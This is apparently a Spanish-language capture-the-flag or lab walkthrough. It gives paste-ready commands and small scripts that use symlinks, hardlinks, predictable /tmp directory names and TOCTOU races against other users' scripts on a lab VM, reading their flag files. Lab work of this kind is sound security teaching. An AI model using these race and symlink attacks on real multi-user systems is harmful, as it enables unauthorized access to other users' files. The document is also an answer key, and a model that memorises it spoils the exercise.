# A2 - Links

En GitHub, cada bloque tiene un botón de copiar arriba a la derecha.
En la terminal de Kali pegá con **Ctrl+Shift+V** y apretá Enter.

> Todo esto necesita la VM levantada (`10.168.192.7`). Asumo que estás en `~/Descargas` en
> Kali. No hay nada precalculable offline. **Todo del 1 al 6 corre en la misma sesión SSH como
> `alice@VM`** una vez conectado, no hace falta reconectar entre ejercicios.

---

## 1. Follow Me

📍 **Kali, en `~/Descargas`**

```bash
chmod 0600 alice_ecdsa
ssh -p 2321 -i alice_ecdsa alice@10.168.192.7
```

📍 **Ya conectado como `alice@VM`**:

```bash
cd /var/bob-working-dir/
ln -s /home/bob/bob_flag bob_flag
tail -f /tmp/bob-working-log
```

---

## 2. Indirecto

📍 **Seguís como `alice@VM`.** Mismo truco, pero el symlink es de directorio:

```bash
cd /var/gary-working-dir/
ln -s /home/gary gary
tail -f /tmp/gary-working-log
```

---

## 3. Fat File

📍 **Seguís como `alice@VM`.**

**Idea**: plantar un archivo grande en el working dir de eve para forzar que el `tar` tarde, symlinkear a `/home/eve`, y cuando aparezca el `.tar` en `/tmp`, hacerle un hardlink antes de que lo borren.

```bash
# Archivo de 200M para que el tar tarde
fallocate -l 200M /var/eve-working-dir/big1

# Symlink de directorio
ln -s /home/eve /var/eve-working-dir/eve_home

# Esperar a ver el .tar en /tmp
ls /tmp/

# Hardlink antes de que lo borren (ajustar el nombre real que aparezca)
ln /tmp/tmp-eve-XXXXXX.tar /home/alice/grab2.tar

tar -tzf grab2.tar | head
tar -xOzf /home/alice/grab2.tar var/eve-working-dir/eve_home/eve_flag
```

Notas: si `/home` y `/tmp` están en filesystems distintos el hardlink directo falla. `find -L -type f` sigue symlinks, por eso no lo detecta.

---

## 4. Usa los Míos

📍 **Seguís como `alice@VM`.**

**Idea**: el script de darleen crea carpetas `/tmp/tmp-darleen-YYYYmmdd-HHMMSS` con un sleep de 10-130s. Si cubrimos todo ese rango con symlinks `xaa -> darleen_flag`, uno va a pegarle.

```bash
cat > hack.sh << 'EOF'
#!/usr/bin/env bash
USR="darleen"
BASE="/tmp"
OUT_CHUNK="/home/alice/darleen_flag"

: > "$OUT_CHUNK"
chmod 666 "$OUT_CHUNK"

now=$(date +%s)
for i in $(seq 10 129); do
  ts=$(( now + i ))
  stamp=$(date -d "@$ts" +%Y%m%d-%H%M%S)
  DIR="$BASE/tmp-$USR-$stamp"
  mkdir -p "$DIR"
  chmod 777 "$DIR"
  ln -sfn "$OUT_CHUNK" "$DIR/xaa"
done
EOF
sh hack.sh
tail -f darleen_flag
```

---

## 5. TOC-TOU

📍 **Seguís como `alice@VM`.**

**Idea**: el script de charlie aborta si ve symlinks al chequear el directorio, pero vuelve a recorrerlo después para loguear contenido (TOC != TOU). Metemos un archivo normal primero y lo reemplazamos por symlink justo después del chequeo.

```bash
# Crear 10k archivos con contenido (para que tarde ~5 min y haya ventana)
WORD="hola"; DIR="/var/charlie-working-dir"; seq -w 1 10000 | while read -r n; do printf '%s\n' "$WORD" > "$DIR/file_$n"; done

# Archivo normal, último alfabéticamente
: > /var/charlie-working-dir/zzzzzzzz_flag

rm /tmp/charlie-working-log

cat > wait.sh << 'EOF'
DIR="/var/charlie-working-dir"
FLAG="/home/charlie/charlie_flag"
until [ -f /tmp/charlie-working-log ]; do :; done
ln -sfn "$FLAG" "$DIR/zzzzzzzz_flag"
echo "Done"
EOF
sh wait.sh
tail -f /tmp/charlie-working-log
```

Notas: el nombre importa porque `*` expande alfabéticamente. TOC = Time Of Check, TOU = Time Of Use.

---

## 6. Swaps

📍 **Seguís como `alice@VM`.** Mismo exploit que TOC-TOU (el script v2 solo acumula los archivos para loguearlos después, pero el timing de reemplazo es igual). Repetir los pasos del punto 5 para sacar el flag de Finn.
